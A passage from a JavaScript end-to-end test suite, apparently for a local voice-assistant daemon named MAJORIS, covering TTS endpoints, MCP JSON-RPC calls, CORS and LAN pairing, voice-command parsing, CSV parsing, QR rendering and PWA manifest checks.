        JSON.stringify(chatReqs[1].body.messages).includes('Helium-3'),
        'Turn 2 LLM messages must include Turn 1 conversation history',
      );
    } finally {
      await daemon.stop();
      await mockLlm.stop();
    }
  });
});

// ===========================================================================
// FEATURE #9 [F09] — Multi-Tier Zero-Key Backend Neural TTS & STT Hook (5 Tests)
// ===========================================================================
describe('Tier 1 — [F09] Multi-Tier Zero-Key Backend Neural TTS & STT Hook', () => {
  test('[F09] GET /api/tts/status detects local mock Kokoro/Piper neural TTS endpoint', async () => {
    const mockTts = await startMockTtsServer();
    const daemon = await startDaemonSubprocess({ ttsUrl: mockTts.url });
    try {
      const res = await fetch(`${daemon.url}/api/tts/status`);
      assert.equal(res.status, 200);
      const body = await res.json();
      assert.equal(body.localNeural, mockTts.url);
      assert.match(String(body.recommendedEngine || ''), /local-neural|kokoro|piper/i);
    } finally {
      await daemon.stop();
      await mockTts.stop();
    }
  });

  test('[F09] POST /api/tts returns valid RIFF/WAV bytes & exposed provider/voice headers', async () => {
    const mockTts = await startMockTtsServer();
    const daemon = await startDaemonSubprocess({ ttsUrl: mockTts.url });
    try {
      const res = await fetch(`${daemon.url}/api/tts`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Origin: 'http://127.0.0.1:7777',
        },
        body: JSON.stringify({ text: 'Systems nominal across all sectors.', lang: 'en' }),
      });
      assert.equal(res.status, 200);
      assert.match(res.headers.get('content-type') || '', /audio\/(wav|mpeg|ogg)/i);
      const buf = Buffer.from(await res.arrayBuffer());
      assert.ok(buf.length > 1000 && buf.subarray(0, 4).toString('ascii') === 'RIFF');
      assert.ok(res.headers.get('x-majoris-voice-provider'), 'Missing X-Majoris-Voice-Provider header');
      assert.ok(res.headers.get('x-majoris-voice-id'), 'Missing X-Majoris-Voice-Id header');
      const exposed = (res.headers.get('access-control-expose-headers') || '').toLowerCase();
      assert.ok(exposed.includes('x-majoris-voice-provider'));
      assert.ok(exposed.includes('x-majoris-voice-id'));
    } finally {
      await daemon.stop();
      await mockTts.stop();
    }
  });

  test('[F09] POST /api/tts returns RFC-compliant 204 with 0-byte empty body when unconfigured', async () => {
    const daemon = await startDaemonSubprocess({ ttsUrl: 'http://127.0.0.1:1', edgeTts: false });
    try {
      const res = await fetch(`${daemon.url}/api/tts`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ text: 'Offline fallback check.', lang: 'en' }),
      });
      assert.equal(res.status, 204);
      const ab = await res.arrayBuffer();
      assert.equal(ab.byteLength, 0, 'HTTP 204 response MUST have 0-byte empty body');
    } finally {
      await daemon.stop();
    }
  });

  test('[F09] cleanForSpeech(text, lang) strips Markdown/URLs & localizes EN vs FR code blocks', async () => {
    const ttsMod = await requireModule('daemon/tts.mjs');
    const NeuralVoiceEngine = requireExport(ttsMod, 'NeuralVoiceEngine', 'daemon/tts.mjs');
    const engine = new NeuralVoiceEngine();
    const sample = 'See **bold** `fn()` at https://example.invalid/doc\n```js\nconst x = 1;\n```';
    const en = engine.cleanForSpeech(sample, 'en');
    const fr = engine.cleanForSpeech(sample, 'fr');
    assert.ok(!en.includes('**') && !en.includes('https://') && !en.includes('```'));
    assert.ok(!fr.includes('**') && !fr.includes('https://') && !fr.includes('```'));
    assert.ok(en.includes('fn()') && fr.includes('fn()'));
    assert.notEqual(en, fr, 'French cleanForSpeech must localize code block phrasing differently from English');
    assert.doesNotMatch(fr, /code output ready in panel/i, 'French speech must NOT leak English code notice');
  });

  test('[F09] Neural TTS LRU cache serves repeated identical requests without re-hitting upstream', async () => {
    const mockTts = await startMockTtsServer();
    const daemon = await startDaemonSubprocess({ ttsUrl: mockTts.url });
    try {
      const payload = JSON.stringify({ text: 'Cache determinism check.', lang: 'en' });
      const r1 = await fetch(`${daemon.url}/api/tts`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: payload,
      });
      const b1 = Buffer.from(await r1.arrayBuffer());
      const r2 = await fetch(`${daemon.url}/api/tts`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: payload,
      });
      const b2 = Buffer.from(await r2.arrayBuffer());
      assert.equal(r1.status, 200);
      assert.equal(r2.status, 200);
      assert.equal(Buffer.compare(b1, b2), 0);
      assert.equal(mockTts.requests.length, 1, `Expected 1 upstream TTS call (2nd cached), got ${mockTts.requests.length}`);
    } finally {
      await daemon.stop();
      await mockTts.stop();
    }
  });
});

// ===========================================================================
// FEATURE #10 [F10] — Bidirectional MCP (Server HTTP+stdio & Client) (5 Tests)
// ===========================================================================
describe('Tier 1 — [F10] Bidirectional MCP (Server HTTP+stdio & Client)', () => {
  let daemon;
  before(async () => {
    daemon = await startDaemonInProcess({
      envOverrides: { MAJORIS_OLLAMA_URL: 'http://127.0.0.1:1', MAJORIS_TTS_URL: 'http://127.0.0.1:1' },
    });
  });
  after(async () => {
    await daemon?.stop();
  });

  test('[F10] POST /api/mcp initialize (2025-03-26) returns capabilities, version 2.2.0 & Mcp-Session-Id', async () => {
    const res = await fetch(`${daemon.url}/api/mcp`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 1,
        method: 'initialize',
        params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 'e2e', version: '1.0' } },
      }),
    });
    assert.equal(res.status, 200);
    assert.ok(res.headers.get('mcp-session-id'), 'Expected Mcp-Session-Id response header');
    const body = await res.json();
    assert.equal(body.result?.protocolVersion, '2025-03-26');
    assert.equal(body.result?.serverInfo?.version, '2.2.0');
    assert.ok(body.result?.capabilities?.tools);
    assert.ok(body.result?.capabilities?.resources);
    assert.ok(body.result?.capabilities?.prompts);
  });

  test('[F10] POST /api/mcp notifications/initialized returns 202 empty body & ping returns {}', async () => {
    const nRes = await fetch(`${daemon.url}/api/mcp`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', method: 'notifications/initialized' }),
    });
    assert.equal(nRes.status, 202);
    assert.equal((await nRes.arrayBuffer()).byteLength, 0, '202 notification reply must have 0-byte body');

    const pRes = await fetch(`${daemon.url}/api/mcp`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'ping' }),
    });
    assert.equal(pRes.status, 200);
    const pBody = await pRes.json();
    assert.deepEqual(pBody.result, {});
  });

  test('[F10] POST /api/mcp tools/list returns >=30 real JSON Schemas & tools/call executes math.eval', async () => {
    const listRes = await fetch(`${daemon.url}/api/mcp`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/list' }),
    });
    const listBody = await listRes.json();
    const tools = listBody.result?.tools || [];
    assert.ok(tools.length >= 30, `Expected >=30 MCP tools, got ${tools.length}`);
    const mathTool = tools.find((t) => t.name === 'math.eval');
    assert.ok(mathTool?.inputSchema?.properties?.expression, 'math.eval must declare expression schema');

    const callRes = await fetch(`${daemon.url}/api/mcp`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 4,
        method: 'tools/call',
        params: { name: 'math.eval', arguments: { expression: '12 * 11' } },
      }),
    });
    assert.equal(callRes.status, 200);
    const callBody = await callRes.json();
    assert.ok(!callBody.result?.isError);
    assert.ok(JSON.stringify(callBody.result?.content).includes('132'));
  });

  test('[F10] POST /api/mcp resources/list + resources/read & prompts/list + prompts/get', async () => {
    const rListRes = await fetch(`${daemon.url}/api/mcp`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 5, method: 'resources/list' }),
    });
    const rList = (await rListRes.json()).result?.resources || [];
    assert.ok(rList.length >= 3, `Expected >=3 MCP resources, got ${rList.length}`);

    const rReadRes = await fetch(`${daemon.url}/api/mcp`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 6,
        method: 'resources/read',
        params: { uri: rList[0].uri },
      }),
    });
    const rRead = await rReadRes.json();
    assert.ok(Array.isArray(rRead.result?.contents) && rRead.result.contents[0]?.text?.length > 0);

    const pListRes = await fetch(`${daemon.url}/api/mcp`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 7, method: 'prompts/list' }),
    });
    const pList = (await pListRes.json()).result?.prompts || [];
    assert.ok(pList.length >= 4, `Expected >=4 MCP prompts, got ${pList.length}`);

    const pGetRes = await fetch(`${daemon.url}/api/mcp`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 8,
        method: 'prompts/get',
        params: { name: pList[0].name },
      }),
    });
    const pGet = await pGetRes.json();
    assert.ok(Array.isArray(pGet.result?.messages) && pGet.result.messages.length >= 1);
  });

  test('[F10] cli.mjs mcp-stdio pipe transport & external MCP Client (/api/mcp/servers) mounting', async () => {
    // (a) Stdio server
    const client = createMcpStdioClient(process.execPath, [repoPath('cli.mjs'), 'mcp-stdio']);
    try {
      const init = await client.request('initialize', {
        protocolVersion: '2025-03-26',
        capabilities: {},
        clientInfo: { name: 'e2e-stdio', version: '1.0' },
      });
      assert.equal(init.result?.protocolVersion, '2025-03-26');
      client.notify('notifications/initialized', {});
      const ping = await client.request('ping');
      assert.deepEqual(ping.result, {});
      const calc = await client.request('tools/call', {
        name: 'math.eval',
        arguments: { expression: '12 * 11' },
      });
      assert.ok(JSON.stringify(calc.result).includes('132'));
      assert.deepEqual(client.getInvalidJsonLines(), [], 'mcp-stdio stdout must contain ONLY valid JSON-RPC');
    } finally {
      await client.close();
    }

    // (b) External MCP HTTP client registration
    const extMcp = await startMockMcpHttpServer();
    try {
      const addRes = await fetch(`${daemon.url}/api/mcp/servers`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ name: 'extsrv', transport: 'http', url: extMcp.url }),
      });
      assert.equal(addRes.status, 200);

      const callRes = await fetch(`${daemon.url}/api/mcp`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          jsonrpc: '2.0',
          id: 99,
          method: 'tools/call',
          params: { name: 'mcp.extsrv.echo_safe', arguments: { text: 'BRIDGE_OK' } },
        }),
      });
      const callBody = await callRes.json();
      assert.ok(JSON.stringify(callBody.result).includes('EXT_ECHO:BRIDGE_OK'));

      const delRes = await fetch(`${daemon.url}/api/mcp/servers/extsrv`, { method: 'DELETE' });
      assert.equal(delRes.status, 200);
    } finally {
      await extMcp.stop();
    }
  });
});

// ===========================================================================
// FEATURE #11 [F11] — Hardened Daemon Server, QR LAN Bridge & CLI Hygiene (5 Tests)
// ===========================================================================
describe('Tier 1 — [F11] Hardened Daemon Server, QR LAN Bridge & CLI Hygiene', () => {
  test('[F11] GET /api/health & GET /api/status return version 2.2.0, online status & >=30 tools', async () => {
    const daemon = await startDaemonInProcess({
      envOverrides: { MAJORIS_OLLAMA_URL: 'http://127.0.0.1:1', MAJORIS_TTS_URL: 'http://127.0.0.1:1' },
    });
    try {
      const hRes = await fetch(`${daemon.url}/api/health`);
      assert.equal(hRes.status, 200);
      const health = await hRes.json();
      assert.equal(health.ok, true);
      assert.equal(health.name, 'MAJORIS 2.0');
      assert.equal(health.version, '2.2.0');
      assert.ok(typeof health.uptimeSec === 'number' && health.uptimeSec >= 0);

      const sRes = await fetch(`${daemon.url}/api/status`);
      assert.equal(sRes.status, 200);
      const status = await sRes.json();
      assert.equal(status.version, '2.2.0');
      assert.ok(Array.isArray(status.toolNames) && status.toolNames.length >= 30);
    } finally {
      await daemon.stop();
    }
  });

  test('[F11] CORS allowlist grants ACAO, PNA header & Access-Control-Expose-Headers to allowlisted origin', async () => {
    const daemon = await startDaemonInProcess({
      envOverrides: { MAJORIS_OLLAMA_URL: 'http://127.0.0.1:1', MAJORIS_TTS_URL: 'http://127.0.0.1:1' },
    });
    try {
      const origin = 'https://halifaabdourahmane93-wq.github.io';
      const pre = await fetch(`${daemon.url}/api/status`, {
        method: 'OPTIONS',
        headers: {
          Origin: origin,
          'Access-Control-Request-Method': 'GET',
          'Access-Control-Request-Private-Network': 'true',
        },
      });
      assert.ok(pre.status === 204 || pre.status === 200);
      assert.equal(pre.headers.get('access-control-allow-origin'), origin);
      assert.equal(pre.headers.get('access-control-allow-private-network'), 'true');
      const exposed = (pre.headers.get('access-control-expose-headers') || '').toLowerCase();
      assert.ok(exposed.includes('x-majoris-voice-provider'));
      assert.ok(exposed.includes('mcp-session-id'));
    } finally {
      await daemon.stop();
    }
  });

  test('[F11] daemon/qr.mjs & GET/POST /api/pair generate 6-digit PIN & #pair= URL fragment', async () => {
    await requireModule('daemon/qr.mjs');
    const daemon = await startDaemonInProcess({
      envOverrides: { MAJORIS_OLLAMA_URL: 'http://127.0.0.1:1', MAJORIS_TTS_URL: 'http://127.0.0.1:1' },
    });
    try {
      const getPair = await fetch(`${daemon.url}/api/pair`);
      assert.equal(getPair.status, 200);
      const data = await getPair.json();
      assert.match(String(data.pin || ''), /^\d{6}$/, 'Expected 6-digit numeric pairing PIN');
      const pairBlob = JSON.stringify(data);
      assert.ok(pairBlob.includes('#pair='), 'Pairing URL must use #pair= fragment (never query token)');

      const postPair = await fetch(`${daemon.url}/api/pair`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ pin: data.pin }),
      });
      assert.equal(postPair.status, 200);
    } finally {
      await daemon.stop();
    }
  });

  test('[F11] SSE GET /api/events streams live events cleanly & closes on abort', async () => {
    const daemon = await startDaemonInProcess({
      envOverrides: { MAJORIS_OLLAMA_URL: 'http://127.0.0.1:1', MAJORIS_TTS_URL: 'http://127.0.0.1:1' },
    });
    const ac = new AbortController();
    try {
      const res = await fetch(`${daemon.url}/api/events`, { signal: ac.signal });
      assert.equal(res.status, 200);
      assert.match(res.headers.get('content-type') || '', /text\/event-stream/i);
      const reader = res.body.getReader();
      const first = await Promise.race([
        reader.read(),
        new Promise((_, rej) => setTimeout(() => rej(new Error('SSE timeout')), 3000)),
      ]);
      const chunk = Buffer.from(first.value || []).toString('utf8');
      assert.ok(chunk.includes('data:') || chunk.includes(':'), 'Expected valid SSE frame');
      ac.abort();
      await reader.cancel().catch(() => {});
    } finally {
      ac.abort();
      await daemon.stop();
    }
  });

  test('[F11] cli.mjs doctor, --help & SIGTERM graceful shutdown exit 0 cleanly', async () => {
    const helpRes = spawnSync(process.execPath, [repoPath('cli.mjs'), '--help'], { encoding: 'utf8' });
    assert.equal(helpRes.status, 0);
    assert.match(helpRes.stdout, /mcp-stdio/i, 'cli.mjs --help should document mcp-stdio');

    const env = createIsolatedEnv('majoris-e2e-doc-');
    try {
      const docRes = spawnSync(process.execPath, [repoPath('cli.mjs'), 'doctor'], {
        encoding: 'utf8',
        env: { ...process.env, HOME: env.rootDir, MAJORIS_OLLAMA_URL: 'http://127.0.0.1:1', MAJORIS_TTS_URL: 'http://127.0.0.1:1' },
      });
      assert.equal(docRes.status, 0);
      const parsed = JSON.parse(docRes.stdout);
      assert.ok(parsed.node && parsed.platform);
    } finally {
      env.cleanup();
    }

    const proc = await startDaemonSubprocess();
    const { code } = await proc.stop({ signal: 'SIGTERM' });
    assert.equal(code, 0, `Expected graceful SIGTERM exit code 0, got ${code}`);
  });
});

// ===========================================================================
// FEATURES #12–#16 Pure Node 22 Frontend Module Tests
// ===========================================================================
describe('Tier 1 — [F12] & [F13] Browser Neural Voice, Chunker & Bilingual Voice-to-Action (Pure Node)', () => {
  test('[F12] web/js/voice.js exports VoiceEngine, detectLang, splitSpeakableSentences, cleanTextForSpeech & parseVoiceCommand', async () => {
    const mod = await requireModule('web/js/voice.js');
    for (const name of ['VoiceEngine', 'detectLang', 'splitSpeakableSentences', 'cleanTextForSpeech', 'parseVoiceCommand']) {
      requireExport(mod, name, 'web/js/voice.js');
    }
  });

  test('[F12] web/js/ttsWorker.js exists, passes node --check, pins onnxruntime-web@1.18.0 & uses Cache API', () => {
    const src = readRepoText('web/js/ttsWorker.js');
    const check = spawnSync(process.execPath, ['--check', repoPath('web/js/ttsWorker.js')], { encoding: 'utf8' });
    assert.equal(check.status, 0, `ttsWorker.js syntax error: ${check.stderr}`);
    assert.match(src, /onnxruntime-web@1\.18\.0/, 'ttsWorker.js must pin onnxruntime-web@1.18.0');
    assert.match(src, /numThreads\s*=\s*(?:1\b|[^;\n]*:\s*1\b)/, 'ttsWorker.js must enforce single-threaded WASM without COOP/COEP');
    assert.match(src, /caches\.open/, 'ttsWorker.js must use iOS-safe Cache API persistence');
    assert.match(src, /\.(release|dispose)\s*\(/, 'ttsWorker.js must release/dispose ONNX sessions');
  });

  test('[F12] splitSpeakableSentences preserves abbreviations & decimals (MAJORIS 2.0, 3.14, Dr. Smith, U.S.)', async () => {
    const mod = await requireModule('web/js/voice.js');
    const splitSpeakableSentences = requireExport(mod, 'splitSpeakableSentences', 'web/js/voice.js');
    const chunks = splitSpeakableSentences(
      'MAJORIS 2.0 runs at 3.14 GHz with Dr. Smith in the U.S. lab. Next phase ready!',
    );
    assert.equal(chunks.length, 2, `Expected 2 sentences, got ${chunks.length}: ${JSON.stringify(chunks)}`);
    assert.ok(chunks[0].includes('MAJORIS 2.0') && chunks[0].includes('Dr. Smith'));
    assert.ok(chunks[1].includes('Next phase ready!'));
  });

  test('[F12] cleanTextForSpeech strips Markdown/URLs & localizes EN vs FR code announcements', async () => {
    const mod = await requireModule('web/js/voice.js');
    const cleanTextForSpeech = requireExport(mod, 'cleanTextForSpeech', 'web/js/voice.js');
    const en = cleanTextForSpeech('Check [Docs](https://example.invalid/a) **bold**:\n```js\nconst x=1;\n```', 'en');
    const fr = cleanTextForSpeech('Voir [Docs](https://example.invalid/a) **gras**:\n```js\nconst x=1;\n```', 'fr');
    assert.ok(!en.includes('https://') && !en.includes('**') && !en.includes('```') && en.includes('Docs'));
    assert.ok(!fr.includes('https://') && !fr.includes('**') && !fr.includes('```') && fr.includes('Docs'));
    assert.doesNotMatch(fr, /code output is displayed|code block displayed/i);
    assert.notEqual(en, fr);
  });

  test('[F13] voice.js detectLang classifies English with French loanwords as en', async () => {
    const mod = await requireModule('web/js/voice.js');
    const detectLang = requireExport(mod, 'detectLang', 'web/js/voice.js');
    assert.equal(detectLang('Meet me at the café to review the résumé'), 'en');
    assert.equal(detectLang('Check system processes and memory usage'), 'en');
  });

  test('[F13] voice.js detectLang classifies unaccented & accented French as fr', async () => {
    const mod = await requireModule('web/js/voice.js');
    const detectLang = requireExport(mod, 'detectLang', 'web/js/voice.js');
    assert.equal(detectLang('quelle heure est-il a paris merci'), 'fr');
    assert.equal(detectLang('Bonjour, comment fonctionne le réacteur'), 'fr');
  });

  test('[F13] parseVoiceCommand detects bilingual stop/cancel commands', async () => {
    const mod = await requireModule('web/js/voice.js');
    const parseVoiceCommand = requireExport(mod, 'parseVoiceCommand', 'web/js/voice.js');
    const stopEn = parseVoiceCommand('stop', 'en');
    const stopFr = parseVoiceCommand('arrête', 'fr');
    assert.ok(stopEn && typeof stopEn === 'object');
    assert.ok(stopFr && typeof stopFr === 'object');
  });

  test('[F13] parseVoiceCommand detects bilingual clear-chat & language-switch intents', async () => {
    const mod = await requireModule('web/js/voice.js');
    const parseVoiceCommand = requireExport(mod, 'parseVoiceCommand', 'web/js/voice.js');
    const clr = parseVoiceCommand('clear chat', 'en');
    const swFr = parseVoiceCommand('switch to french', 'en');
    const swEn = parseVoiceCommand('passe en anglais', 'fr');
    assert.ok(clr && typeof clr === 'object');
    assert.ok(swFr && JSON.stringify(swFr).toLowerCase().includes('fr'));
    assert.ok(swEn && JSON.stringify(swEn).toLowerCase().includes('en'));
  });

  test('[F13] parseVoiceCommand returns null for normal knowledge queries', async () => {
    const mod = await requireModule('web/js/voice.js');
    const parseVoiceCommand = requireExport(mod, 'parseVoiceCommand', 'web/js/voice.js');
    assert.equal(parseVoiceCommand('Explain how quantum annealing works', 'en'), null);
    assert.equal(parseVoiceCommand('Explique comment fonctionne le gyroscope', 'fr'), null);
  });
});

describe('Tier 1 — [F14] Browser LLM Worker & Hardened Standalone Brain (Pure Node)', () => {
  test('[F14] web/js/llmWorker.js exists & passes node --check; neuralEngine.js exports NeuralEngine', async () => {
    const abs = repoPath('web/js/llmWorker.js');
    assert.ok(fs.existsSync(abs), 'Expected web/js/llmWorker.js');
    const check = spawnSync(process.execPath, ['--check', abs], { encoding: 'utf8' });
    assert.equal(check.status, 0, `llmWorker.js syntax error: ${check.stderr}`);

    const mod = await requireModule('web/js/neuralEngine.js');
    requireExport(mod, 'NeuralEngine', 'web/js/neuralEngine.js');
  });

  test('[F14] web/js/localBrain.js exports LocalBrain, detectLang & pure safeMathEval (zero new Function)', async () => {
    const src = readRepoText('web/js/localBrain.js');
    assert.doesNotMatch(src, /new\s+Function\s*\(/, 'localBrain.js must NOT use new Function()');
    const mod = await requireModule('web/js/localBrain.js');
    requireExport(mod, 'LocalBrain', 'web/js/localBrain.js');
    requireExport(mod, 'detectLang', 'web/js/localBrain.js');
    requireExport(mod, 'safeMathEval', 'web/js/localBrain.js');
  });

  test('[F14] localBrain.js safeMathEval evaluates arithmetic, powers, roots & trig accurately', async () => {
    const mod = await requireModule('web/js/localBrain.js');
    const safeMathEval = requireExport(mod, 'safeMathEval', 'web/js/localBrain.js');
    assert.equal(safeMathEval('2 + 3 * 4'), 14);
    assert.equal(safeMathEval('(12 * 12) + sqrt(16)'), 148);
    assert.equal(safeMathEval('2 ^ 10'), 1024);
    assert.equal(safeMathEval('abs(-7.5) + round(2.6)'), 10.5);
    assert.equal(safeMathEval('sin(0) + cos(0)'), 1);
  });

  test('[F14] localBrain.js detectLang matches voice.js weighted bilingual classification', async () => {
    const brainMod = await requireModule('web/js/localBrain.js');
    const voiceMod = await requireModule('web/js/voice.js');
    const d1 = requireExport(brainMod, 'detectLang', 'web/js/localBrain.js');
    const d2 = requireExport(voiceMod, 'detectLang', 'web/js/voice.js');
    for (const sample of [
      'Meet me at the café near the résumé office',
      'quelle heure est-il a paris merci',
      'Bonjour, explique-moi comment fonctionne le système',
      'Inspect local CPU telemetry and run diagnostics',
    ]) {
      assert.equal(d1(sample), d2(sample), `Mismatch between localBrain & voice detectLang on "${sample}"`);
    }
  });
});

describe('Tier 1 — [F15] & [F16] Client Multimodal Transposer & SVG QR (Pure Node)', () => {
  test('[F15] transposer.js exports all PROJECT.md contract functions', async () => {
    const mod = await requireModule('web/js/transposer.js');
    for (const name of [
      'transposeInput',
      'transposeFile',
      'transposeClipboardEvent',
      'parseCSV',
      'analyzeCodeStructure',
      'compactArtifactForContext',
    ]) {
      requireExport(mod, name, 'web/js/transposer.js');
    }
  });

  test('[F15] parseCSV parses RFC-4180 quoted commas, escaped quotes & computes numeric stats', async () => {
    const mod = await requireModule('web/js/transposer.js');
    const parseCSV = requireExport(mod, 'parseCSV', 'web/js/transposer.js');
    const parsed = parseCSV(SAMPLE_CSV_COMMA);
    assert.equal(parsed.headers?.length ?? parsed.columns?.length, 4);
    assert.equal(parsed.rows?.length, 3);
    const firstRow = JSON.stringify(parsed.rows[0]);
    assert.ok(firstRow.includes('Alpha, Core'), 'Quoted comma must remain in single cell');
    assert.ok(firstRow.includes('Quoted "value", ok') || firstRow.includes('Quoted \\"value\\", ok'));
  });

  test('[F15] parseCSV auto-detects European semicolon & TSV delimiters with French diacritics', async () => {
    const mod = await requireModule('web/js/transposer.js');
    const parseCSV = requireExport(mod, 'parseCSV', 'web/js/transposer.js');
    const semi = parseCSV(SAMPLE_CSV_SEMICOLON);
    assert.equal(semi.headers?.length ?? semi.columns?.length, 4);
    assert.equal(semi.rows?.length, 2);
    assert.ok(JSON.stringify(semi).includes('Île-de-France'));

    const tsv = parseCSV(SAMPLE_TSV);
    assert.equal(tsv.headers?.length ?? tsv.columns?.length, 3);
    assert.equal(tsv.rows?.length, 3);
  });

  test('[F15] analyzeCodeStructure extracts JS classes, functions, imports & line count', async () => {
    const mod = await requireModule('web/js/transposer.js');
    const analyzeCodeStructure = requireExport(mod, 'analyzeCodeStructure', 'web/js/transposer.js');
    const info = analyzeCodeStructure(SAMPLE_JS_CODE, 'collector.js');
    const blob = JSON.stringify(info);
    assert.ok(blob.includes('TelemetryCollector'));
    assert.ok(blob.includes('computeDigest'));
    assert.ok((info.lines ?? info.lineCount ?? 0) >= 15);
  });

  test('[F15] transposeFile produces standard artifact shape & compactArtifactForContext bounds output', async () => {
    const mod = await requireModule('web/js/transposer.js');
    const transposeFile = requireExport(mod, 'transposeFile', 'web/js/transposer.js');
    const compactArtifactForContext = requireExport(mod, 'compactArtifactForContext', 'web/js/transposer.js');

    const jsonFile = new File([SAMPLE_NESTED_JSON], 'telemetry.json', { type: 'application/json' });
    const art = await transposeFile(jsonFile, { lang: 'en' });
    assert.ok(art.id && art.kind && art.title);
    assert.ok(Array.isArray(art.kpis));
    assert.equal(typeof art.summary, 'string');
    assert.equal(typeof art.extractedText, 'string');
    assert.ok(Array.isArray(art.tags));
    assert.ok(art.createdAt);

    const compact = compactArtifactForContext(art);
    assert.ok(compact);
    const compactStr = typeof compact === 'string' ? compact : JSON.stringify(compact);
    assert.ok(compactStr.length > 10 && compactStr.length <= 6000);
  });

  test('[F16] web/js/qr.js renderQrSvg generates deterministic valid inline cyan SVG QR code', async () => {
    const mod = await requireModule('web/js/qr.js');
    const renderQrSvg = requireExport(mod, 'renderQrSvg', 'web/js/qr.js');
    const svg1 = renderQrSvg('http://192.168.1.42:7777/#pair=123456', {
      size: 180,
      fg: '#00e5ff',
      bg: '#01070f',
    });
    const svg2 = renderQrSvg('http://192.168.1.42:7777/#pair=123456', {
      size: 180,
      fg: '#00e5ff',
      bg: '#01070f',
    });
    assert.equal(svg1, svg2, 'QR SVG output must be deterministic');
    assert.match(svg1, /^<svg[\s>]/i);
    assert.match(svg1, /<\/svg>\s*$/i);
    assert.match(svg1, /viewBox=/i);
    assert.ok(svg1.includes('#00e5ff') && svg1.includes('#01070f'));
    assert.match(svg1, /<(rect|path)\b/i);
  });

  test('[F16] web/js/qr.js renderQrSvg encodes distinct LAN #pair= URLs into distinct SVG matrices', async () => {
    const mod = await requireModule('web/js/qr.js');
    const renderQrSvg = requireExport(mod, 'renderQrSvg', 'web/js/qr.js');
    const a = renderQrSvg('http://192.168.1.10:7777/#pair=111111&token=aaa111');
    const b = renderQrSvg('http://192.168.1.10:7777/#pair=999999&token=zzz999');
    assert.notEqual(a, b, 'Distinct pairing payloads must generate distinct QR codes');
  });
});

// ===========================================================================
// FEATURES #17, #19, #20 Static Asset, CSS, PWA & Ops Contract Tests
// ===========================================================================
describe('Tier 1 — [F17] Arc-Reactor Static & CSS Contracts', () => {
  test('[F17] majoris.css enforces obsidian/cyan palette, active var(--chamfer), [data-core-mode] & zero --jade', () => {
    const css = readRepoText('web/css/majoris.css');
    assert.match(css, /var\(\s*--chamfer\s*\)/);
    assert.doesNotMatch(css, /--jade\b/i);
    const modeSelectors = css.match(/\[data-core-mode/g) || [];
    assert.ok(modeSelectors.length >= 2, `Expected >=2 [data-core-mode] CSS selectors, got ${modeSelectors.length}`);
  });

  test('[F17] arcCore.js uses zero shadowBlur in hot draw loop & main.js uses unified rAF', () => {
    const arc = readRepoText('web/js/arcCore.js');
    const main = readRepoText('web/js/main.js');
    assert.doesNotMatch(arc, /\.shadowBlur\s*=/, 'arcCore.js must avoid shadowBlur in hot render loop for 60+ FPS');
    assert.doesNotMatch(main, /requestAnimationFrame\s*\(\s*drawMiniScope\s*\)/, 'main.js must unify oscilloscope inside ArcCore rAF');
  });
});

describe('Tier 1 — [F19] Production Mobile & PWA Installability Contracts', () => {
  test('[F19] manifest.webmanifest defines standalone display, id, >=2 shortcuts, share_target & PNG icons', () => {
    const m = JSON.parse(readRepoText('manifest.webmanifest'));
    assert.equal(m.display, 'standalone');
    assert.equal(m.background_color?.toLowerCase(), '#01070f');
    assert.equal(m.theme_color?.toLowerCase(), '#01070f');
    assert.ok(typeof m.id === 'string' && m.id.length > 0, 'manifest.webmanifest missing id');
    assert.ok(Array.isArray(m.shortcuts) && m.shortcuts.length >= 2, 'manifest.webmanifest needs >=2 shortcuts');
    assert.ok(m.share_target && typeof m.share_target.action === 'string', 'manifest.webmanifest missing share_target');

    const icons = Array.isArray(m.icons) ? m.icons : [];
    assert.ok(icons.some((i) => i.type === 'image/png' && i.sizes === '192x192'), 'Missing 192x192 PNG icon');
    assert.ok(
      icons.some((i) => i.type === 'image/png' && i.sizes === '512x512' && (!i.purpose || i.purpose.includes('any'))),
      'Missing 512x512 any PNG icon',
    );
    assert.ok(
      icons.some((i) => i.type === 'image/png' && i.sizes === '512x512' && String(i.purpose || '').includes('maskable')),
      'Missing 512x512 maskable PNG icon',
    );
  });

  test('[F19] All 4 raster PNG icons exist on disk with valid PNG magic & exact IHDR dimensions', () => {
    const expected = [
      ['web/icons/apple-touch-icon.png', 180, 180],
      ['web/icons/icon-192.png', 192, 192],
      ['web/icons/icon-512.png', 512, 512],
      ['web/icons/icon-maskable-512.png', 512, 512],
    ];
    const pngSig = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    for (const [rel, w, h] of expected) {
      const abs = repoPath(rel);
      assert.ok(fs.existsSync(abs), `Missing PWA PNG icon: ${rel}`);
      const buf = fs.readFileSync(abs);
      assert.equal(Buffer.compare(buf.subarray(0, 8), pngSig), 0, `${rel} invalid PNG signature`);
      assert.equal(buf.subarray(12, 16).toString('ascii'), 'IHDR', `${rel} missing IHDR chunk`);
